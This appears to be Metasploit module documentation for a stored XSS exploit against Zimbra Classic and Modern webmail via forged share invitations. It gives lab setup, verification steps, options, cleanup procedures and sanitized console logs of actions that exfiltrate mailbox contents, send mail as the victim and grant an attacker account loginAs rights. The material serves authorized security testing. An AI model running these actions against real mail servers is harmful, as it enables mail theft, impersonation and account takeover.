## Vulnerable Application

CVE-2026-93641 and CVE-2026-93642 are separate stored cross-site scripting
paths in the Classic and Modern Zimbra Collaboration clients. Both start with
the same provenance failure: Zimbra promotes an unauthenticated inbound
`xml/x-zimbra-share` MIME part to an actionable share invitation without
checking that Zimbra generated it or that the asserted share exists.

The Classic client HTML-encodes `grantor.name` but, when that name is empty,
falls back to raw `grantor.email` and assigns the result to `innerHTML`. The
Modern client passes raw `grantor.name` to a localized markup parser. Although
that parser removes direct script elements, it retains an iframe and its
attacker-controlled `srcdoc` attribute. The nested script then executes in an
unsandboxed same-origin document.

Both paths execute before backend share acceptance. The forged values can use
random grantor and grantee UUIDs and an arbitrary link ID because no actual
share, valid account identifier, or target item is required. The victim must
be signed in with sharing enabled, select or open the message in the chosen
client, and click **Accept Share**.

The module was manually exercised against ZCS 10.1.16 Network Edition on
Ubuntu 22.04 x64. Zimbra releases before 10.1.21 are affected. Zimbra 10.1.21
encodes the Classic fallback and Modern owner field before their HTML sinks.

`check` only probes SMTP and returns `Unknown` because the banner cannot establish either client-side vulnerability.
AutoCheck defaults to `false`. `PROBE` establishes execution after the recipient clicks the stock **Accept Share** button.
`CUSTOM` delivers operator-supplied JavaScript. The bundled `READ_MAIL`,
`SEND_MAIL`, and `GRANT_LOGINAS` actions use the signed-in browser's CSRF token
and authentication cookie to perform specific mailbox operations.

### Lab setup

Follow the [Zimbra 10.1.16 VM setup instructions][zimbra-lab] for Ubuntu 22.04
Network Edition, trial-license activation, and installation from an archived
package manifest. The tested VM has these packages:

```text
zimbra-patch                10.1.16.1770142646-2.u22
zimbra-mbox-webclient-war   10.1.16.1770139981-1.u22
zimbra-modern-ui           4.48.0.1768303686-1.u22
zimbra-modern-zimlets      4.48.0.1768303686-1.u22
```

The [10.1.16 release page][zimbra-release] lists the package versions. Keep the
release-specific repository configured while reproducing this version; an
unrestricted upgrade installs the fixed web clients. Confirm the installation:

```bash
sudo -iu zimbra /opt/zimbra/bin/zmcontrol -v
dpkg-query -W -f='${Package}\t${Version}\n' zimbra-patch zimbra-mbox-webclient-war zimbra-modern-ui zimbra-modern-zimlets
```

Create an ordinary recipient account, substituting the lab's actual mail domain
and a password chosen for the account:

```bash
sudo -iu zimbra /opt/zimbra/bin/zmprov ca victim@lab.example '<victim-password>' zimbraFeatureSharingEnabled TRUE
sudo -iu zimbra /opt/zimbra/bin/zmprov ma victim@lab.example zimbraPrefGroupMailBy message
```

Confirm ordinary SMTP delivery from the chosen `MAILFROM` address. Sign into
the recipient account separately in Classic and Modern, and confirm sharing is
available. Classic testing uses the full-message view; Modern uses the right-side
reading pane. No real folder share or mailbox credentials in Metasploit are
needed. For `GRANT_LOGINAS`, create a separate ordinary grantee account and keep
its credentials for the independent access and cleanup checks.

[zimbra-lab]: ../http/zimbra_email_impersonation.md#lab-setup
[zimbra-release]: https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.16#Packages

## Verification Steps

### Independent callback probe

1. Start Metasploit Framework from the source checkout.
2. Run: `use auxiliary/admin/smtp/zimbra_forged_share_xss`
3. Run: `set RHOSTS <zimbra-smtp-host>` (one SMTP relay; `RHOST` is an alias).
4. Run: `set MAILTO <victim-mailbox>`
5. Run `set CLIENT CLASSIC` or `set CLIENT MODERN`, and set `MAILFROM` to an address the SMTP server accepts.
6. Set `SRVHOST` to the listener address. Set `URIHOST` as well when the
   browser must use a different address.
7. Run: `check`
8. Run: `run`
9. Have the recipient open the exact message and click **Accept Share**.
   In Classic, double-click the Inbox row to open the full message view.
   In Modern, enable the right-side reading pane and select the message.
10. Verify the token-bearing callback stops the module job.

The default probe navigates the affected browser tab to the module's HTTP
listener. This top-level navigation worked from both HTTPS web clients in the
test deployment without provisioning a trusted listener certificate.

### Operator-supplied JavaScript

1. Follow steps 1 through 5 above.
2. Run: `set ACTION CUSTOM`
3. Set exactly one of `JAVASCRIPT` or `JAVASCRIPT_FILE`.
4. Run: `run`
5. Trigger **Accept Share** and independently verify the JavaScript effect.

`CUSTOM` reports SMTP acceptance only as delivery evidence.

### Bundled mailbox operations

1. Configure SMTP delivery and select `CLIENT CLASSIC` or `CLIENT MODERN` as
   above. Set `SRVSSL true`, `URIHOST`, and `SSLCert` for an HTTPS listener whose
   certificate the victim browser trusts. The module requires HTTPS unless
   `AllowInsecureCallback` is explicitly enabled; HTTPS webmail normally blocks
   background requests to an HTTP receiver.
2. Deliver a uniquely titled test message with a small binary attachment to the
   victim mailbox and leave it unread. Retain the original message and attachment
   for comparison. Set `ACTION READ_MAIL`, a `QUERY` matching that title, and
   `MAX_MESSAGES`.
   Run the module, open its message, and click **Accept Share**. Inspect the
   `.eml` loot and confirm that an attachment and the message's read state were
   preserved.
3. Set `ACTION SEND_MAIL`, `RECIPIENT`, `MESSAGE_SUBJECT`, and `MESSAGE_BODY`.
   Run and trigger the new invitation. The module saves a recovery receipt before
   permitting the send. Inspect the completion receipt and independently confirm
   delivery from the victim's account.
4. Set `ACTION GRANT_LOGINAS` and `GRANTEE` to an existing test account. Run and
   trigger the invitation. Before a new grant is attempted, the module saves a
   recovery receipt containing the resolved account IDs. Use
   `auxiliary/admin/http/zimbra_loginas_delegation`
   with the grantee's credentials and `ACTION LIST` or `READ` to verify fresh
   delegated access. Start a new module instance so it obtains a new grantee
   authentication token; confirm it can retrieve the fixture message. If the
   result reports a newly changed grant, confirm it belongs to this test before
   using `REVOKE` with owner credentials. Preserve pre-existing or unchanged access.

The result receiver authorizes one browser execution per run. The stage first
confirms that the signed-in account is the configured `MAILTO` mailbox, including
when `MAILTO` is an alias. A forwarded copy opened by another account is refused
without consuming the run. After the intended account claims it, another tab
cannot repeat the operation. The stage never retries Zimbra writes.

The receiver acknowledges an identical retried result without storing it twice
and remains available for two seconds after a terminal result is saved. A retry
that arrives after shutdown may still fail. The browser preserves a completed
mailbox operation separately from an unconfirmed collector receipt. If the
receiver rejects a terminal result after approving a write, the job ends with an
uncertain outcome and directs the operator to the recovery receipt. Stopping
the job cancels acknowledgements that have not begun transmission and waits for
any acknowledgement already being transmitted. That response may still reach the
browser and start a mailbox write after stopping was requested; it cannot be
recalled. Direct cancellation also releases a waiting collector with an interrupted
result. Partial mail collection remains in loot if a later item fails.
There is no automatic receipt deadline. If the browser closes or every receipt
acknowledgement is lost, stop the job manually. Follow the recovery steps below
for any approved send or grant before retrying.

If a send is interrupted, first establish that the browser-approved request has
completed or otherwise settled. A missing Sent copy or a fixed delay cannot prove
this. If settlement cannot be established, retain the receipt and keep the outcome
unresolved. Once it has settled, use the receipt to inspect Sent, the recipient
mailbox, or administrator mail logs before starting another run. The receipt
records the canonical sender account, recipient, subject, SHA-256 of the configured
UTF-8 plain-text body, and Zimbra send UID. It records an intended send, not proof
of acceptance or delivery. Zimbra's recent-send UID cache is not a durable
exactly-once guarantee, and a successful send may have no retained Sent copy.

If a new grant's final response is lost or the browser closes, wait for the
request to settle, inspect the owner's `loginAs` permissions, and use the saved
recovery receipt to identify the owner and grantee. Remove the permission only
when that is the intended final state. Zimbra supplies no per-grant ownership
identifier, so the module does not automatically revoke an uncertain grant.

The companion delegation module is proposed in [PR 22223][loginas-pr]. If it is
not installed, a Zimbra administrator can inspect and remove the same allow
entry using the UUIDs in the recovery receipt. First confirm that both UUIDs
still identify the intended accounts. Run the revoke only when the desired
final state is that the grantee has no `loginAs` access:

```bash
sudo -iu zimbra zmprov ga '<owner-uuid>' zimbraId zimbraMailDeliveryAddress zimbraACE
sudo -iu zimbra zmprov ga '<grantee-uuid>' zimbraId zimbraMailDeliveryAddress
sudo -iu zimbra zmprov rvr account '<owner-uuid>' usr '<grantee-uuid>' loginAs
sudo -iu zimbra zmprov ckr account '<owner-uuid>' '<grantee-uuid>' loginAs
```

The final rights check should deny access. Compare the owner's complete ACL
with its intended state and confirm denial from a fresh grantee session.

[loginas-pr]: https://github.com/rapid7/metasploit-framework/pull/22223

If SMTP delivery is interrupted, the module identifies the Message-ID whose
delivery is uncertain. Inspect the recipient mailbox before retrying. Remove
the exact invitation and any test-owned sent messages during cleanup. Clicking
**Accept Share** executes the payload before actual share creation; the module
does not need to create a mailbox mountpoint.

## Options

### CLIENT

Selects the independent `CLASSIC` grantor-email sink or `MODERN`
grantor-name/srcdoc sink. `CLASSIC` is the default.

### MAILFROM

There is no default; set an address accepted by the target SMTP service.

Ordinary SMTP envelope sender. This is independent from the malicious share
model. The inherited `USERNAME` and `PASSWORD` configure SMTP AUTH only; the
exploit itself uses no Zimbra account credential.

`MAILFROM`, `MAILTO`, `HEADER_FROM`, and the Modern `GRANTOR_EMAIL` accept
unquoted ASCII addresses with a hostname domain. Display names, quoted local
parts, and IP address literals are not supported.

### MAILTO

Target mailbox and forged `grantee.email` value.

### USERNAME, PASSWORD, SmtpCAFile, and SSLServerNameIndication

The inherited `USERNAME` and `PASSWORD` configure SMTP AUTH. Authentication
requires STARTTLS or implicit TLS with a trusted relay certificate and matching
hostname. For a private CA, set `SmtpCAFile` to its PEM certificate file. When
`RHOST` is an IP address, set `SSLServerNameIndication` to the relay's certificate
hostname. Credential-free delivery remains available when the relay permits it.

### HEADER_FROM

Ordinary RFC From address for the carrier email. It defaults to `MAILFROM`.

### PAYLOAD_DOMAIN

Domain appended after the Classic grantor-email image. It defaults to the
domain in `MAILFROM` and applies only to `CLIENT CLASSIC`.

### GRANTOR_EMAIL

Ordinary grantor email paired with the Modern grantor-name payload. It defaults
to `HEADER_FROM` and applies only to `CLIENT MODERN`.

### LINK_NAME

Displayed forged share name. Its default is `Shared Documents`.

### JAVASCRIPT and JAVASCRIPT_FILE

UTF-8 JavaScript used by `CUSTOM`. Set exactly one. The module encodes UTF-16
code units as `String.fromCharCode` expressions so quote, markup, and Unicode
characters retain their meaning through both share carriers. The maximum
source size is 65,536 UTF-8 bytes, including a bundled action's generated code
and configuration.

### EXIT_ON_CALLBACK

When true, `PROBE` finishes after its first exact token-bearing callback.
Its HTTP resource is removed when the job finishes.
Set it false to keep the listener available until the background job is stopped manually.

### QUERY, MAX_MESSAGES, and MAX_ITEM_BYTES

`READ_MAIL` searches with `QUERY` (default `is:anywhere`) and collects at most
`MAX_MESSAGES` messages (default 25, range 1–1000). Each raw message is limited
to `MAX_ITEM_BYTES` (default 16 MiB, maximum 64 MiB). The complete MIME message
includes attachments. Collection leaves each message's read state unchanged.
The search is paginated; it is not a mailbox snapshot.

### RECIPIENT, MESSAGE_SUBJECT, and MESSAGE_BODY

These values are required by `SEND_MAIL`. `RECIPIENT` is one ordinary ASCII
email address. The subject and body are XML-compatible text; the body is sent
as `text/plain`. Zimbra sends the message from the signed-in account and may
retain its usual Sent copy. If the result is uncertain, first establish that
the original request has settled, then inspect the receipt, Sent, the recipient
mailbox, or administrator mail logs before another run. A missing Sent copy
does not prove that the message was not sent.

### GRANTEE

The existing Zimbra account receiving the `loginAs` right. The stage resolves
its canonical address and account ID before inspecting or changing permissions.
`GRANT_LOGINAS`
preserves a matching allow entry and refuses to replace an explicit denial.
The action verifies the permission through `GetPermissionRequest`; fresh
grantee-session access is a separate check. A successful grant persists until
the mailbox owner or an administrator revokes it. The completion receipt records
both the preflight state and whether `GrantPermissionResponse` acknowledged a
changed entry. The earlier `zimbra.xss.recovery` loot file survives an interrupted
operation and contains no credentials or authentication tokens. Recovery files,
collected messages, and completion receipts are created with owner-only permissions.

### AllowInsecureCallback

Defaults to false. Set it true only when plaintext HTTP is acceptable for the
selected mailbox operation. This sends collected messages, result details, and
the receiver's capability over HTTP. It does not override the browser's mixed
content restrictions.

### SRVHOST, SRVPORT, SRVSSL, URIHOST, URIPORT, and URIPATH

Inherited HTTP server options controlling the callback/result listener and
browser-visible URL. Each job requires an unused `SRVPORT` and owns a dedicated
listener. Other HTTP or RPC jobs cannot share it. The receiver bounds request
headers to 32 KiB before buffering them. After the headers are parsed, only
the exact capability-bearing POST receives the configured body allowance;
other requests and `PROBE` have a zero body allowance. An oversized request
closes the connection. The collector checks the capability again before
processing or saving a result.
`URIHOST` and `URIPORT` can differ from the local bind address. A TLS listener
requires a certificate accepted by the victim browser.

## Actions

### PROBE

Starts the callback listener and delivers a message for the selected client.
The JavaScript constructs the token at runtime after checking the selected client.
The module records the callback client and reports the applicable CVE after receiving that request.

### CUSTOM

Delivers operator-supplied JavaScript through the selected sink. It exits
after SMTP acceptance without reporting unverified execution.

### READ_MAIL

Searches for matching messages and retrieves their raw content through the
victim's browser. Each message is saved as `message/rfc822` loot, followed by a
JSON completion receipt. This action does not modify the mailbox.

### SEND_MAIL

Uses `SendMsgRequest` and records the recipient and any saved-copy message ID
as JSON loot. A recovery receipt is saved before the request, and the completion
receipt identifies the same send UID. A successful response without an item ID
means no Sent copy was retained. The SOAP response confirms server acceptance;
recipient delivery should be verified separately.

### GRANT_LOGINAS

Uses the legacy mail-namespace permission handler, reads back the selected
allow entry, and records whether it was already present. The separate
delegation module can then use the grantee's credentials outside the victim's
browser session. The relevant authorization flaw is distinct from forged-share XSS.

## Scenarios

### ZCS 10.1.16 Network Edition on Ubuntu 22.04 x64 - Classic PROBE

The following probe output predates the bundled mailbox actions and escaped User-Agent display. It was captured on the licensed ZCS
`10.1.16.GA.4655.UBUNTU22_64 NETWORK` lab. Account credentials and network addresses
are redacted.

The victim opened the exact message in the Classic full-message view and used
the stock Accept Share control.

```text
msf auxiliary(admin/smtp/zimbra_forged_share_xss) > check

[*] <target-host>:25 - Cannot reliably check exploitability. SMTP is reachable; a stored-message browser test is needed to identify Zimbra forged-share XSS
msf auxiliary(admin/smtp/zimbra_forged_share_xss) > run

[*] Auxiliary module running as background job 0.

[!] <target-host>:25 - AutoCheck is disabled, proceeding with exploitation
[*] <target-host>:25 - Using URL: http://<listener-host>:34909/msf-95c5c898af828917
[*] <target-host>:25 - Delivering a forged share invitation for Zimbra Classic to <victim>
[*] <target-host>:25 - Starting tls
[+] <target-host>:25 - SMTP accepted the forged share invitation (250 2.0.0 Ok: queued as A9054168DA3)
[*] <target-host>:25 - Waiting for the recipient to open the message in Zimbra Classic and click Accept Share
[+] <target-host>:25 - Zimbra Classic forged-share JavaScript callback received from <listener-host> with Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
[*] <target-host>:25 - Server stopped.
```

### ZCS 10.1.16 Network Edition on Ubuntu 22.04 x64 - Modern PROBE

The victim selected the exact message in Modern and clicked Accept Share.

```text
msf auxiliary(admin/smtp/zimbra_forged_share_xss) > check

[*] <target-host>:25 - Cannot reliably check exploitability. SMTP is reachable; a stored-message browser test is needed to identify Zimbra forged-share XSS
msf auxiliary(admin/smtp/zimbra_forged_share_xss) > run

[*] Auxiliary module running as background job 0.

[!] <target-host>:25 - AutoCheck is disabled, proceeding with exploitation
[*] <target-host>:25 - Using URL: http://<listener-host>:43563/msf-d4f7666e8c1e04f6
[*] <target-host>:25 - Delivering a forged share invitation for Zimbra Modern to <victim>
[*] <target-host>:25 - Starting tls
[+] <target-host>:25 - SMTP accepted the forged share invitation (250 2.0.0 Ok: queued as 48242168DA3)
[*] <target-host>:25 - Waiting for the recipient to open the message in Zimbra Modern and click Accept Share
[+] <target-host>:25 - Zimbra Modern forged-share JavaScript callback received from <listener-host> with Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
[*] <target-host>:25 - Server stopped.
```

Both browser callbacks were observed independently. The exact messages were
removed, display preferences were restored, and permissions, filters, and
mountpoints matched their starting state.

### ZCS 10.1.16 Network Edition on Ubuntu 22.04 x64 - Bundled mailbox actions

The December 7 source matrix exercised ten cases in each client. Modern used
its ordinary login form to initialize the CSRF token. Both clients recovered
byte-identical raw MIME and a binary attachment without changing the fixture's
unread state. A forwarded copy opened by the wrong account left the receiver
unclaimed; the intended recipient then completed the same run.

SEND_MAIL delivered once when its first terminal HTTP acknowledgement was
lost, and its identical receipt retry succeeded. A separate send completed
without retaining a Sent copy. Both clients saved the pre-send and pre-grant
recovery records, established fresh delegated access, preserved an existing
allow entry, and rejected self-grants and oversized collection. The fixture
used the recorded UUIDs for administrator revocation, verified denial from a
fresh grantee session, removed its exact messages, and restored permissions,
filters, display preferences, and mountpoints.

The following output is sanitized from those actual module runs.

#### Classic mailbox actions

```text
[+] <target-host>:25 - READ_MAIL completed: {"mailbox":"<victim>","messages":1}
[*] <target-host>:25 - Send recovery receipt saved to <loot-file>
[+] <target-host>:25 - SEND_MAIL completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","recipient":"<attacker>","sendUid":"<send-uid>","id":"495","saved":true}
[*] <target-host>:25 - Send recovery receipt saved to <loot-file>
[+] <target-host>:25 - SEND_MAIL completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","recipient":"<attacker>","sendUid":"<send-uid>","id":null,"saved":false}
[*] <target-host>:25 - Grant recovery receipt saved to <loot-file>
[+] <target-host>:25 - GRANT_LOGINAS completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","grantee":"<attacker>","granteeId":"<account-uuid>","preexisting":false,"right":"loginAs","changed":true}
[+] <target-host>:25 - GRANT_LOGINAS completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","grantee":"<attacker>","granteeId":"<account-uuid>","preexisting":true,"right":"loginAs","changed":false}
```

#### Modern mailbox actions

```text
[+] <target-host>:25 - READ_MAIL completed: {"mailbox":"<victim>","messages":1}
[*] <target-host>:25 - Send recovery receipt saved to <loot-file>
[+] <target-host>:25 - SEND_MAIL completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","recipient":"<attacker>","sendUid":"<send-uid>","id":"507","saved":true}
[*] <target-host>:25 - Send recovery receipt saved to <loot-file>
[+] <target-host>:25 - SEND_MAIL completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","recipient":"<attacker>","sendUid":"<send-uid>","id":null,"saved":false}
[*] <target-host>:25 - Grant recovery receipt saved to <loot-file>
[+] <target-host>:25 - GRANT_LOGINAS completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","grantee":"<attacker>","granteeId":"<account-uuid>","preexisting":false,"right":"loginAs","changed":true}
[+] <target-host>:25 - GRANT_LOGINAS completed: {"mailbox":"<victim>","mailboxId":"<account-uuid>","grantee":"<attacker>","granteeId":"<account-uuid>","preexisting":true,"right":"loginAs","changed":false}
```

## Side Effects

The stored message remains in the mailbox, mail transport and browser activity
appear in logs, and forwarding rules can create additional copies. `PROBE`
navigates the affected tab away from Zimbra. The module has no mailbox
credential and cannot remove delivered copies; delete the exact test subject
from the victim and any known forwarding recipients after validation.
`SEND_MAIL` creates a delivered message and may create a Sent copy.
`GRANT_LOGINAS` leaves its verified permission in place. Use the owner-authorized
cleanup described above, and inspect these artifacts before retrying an
operation whose result was interrupted.
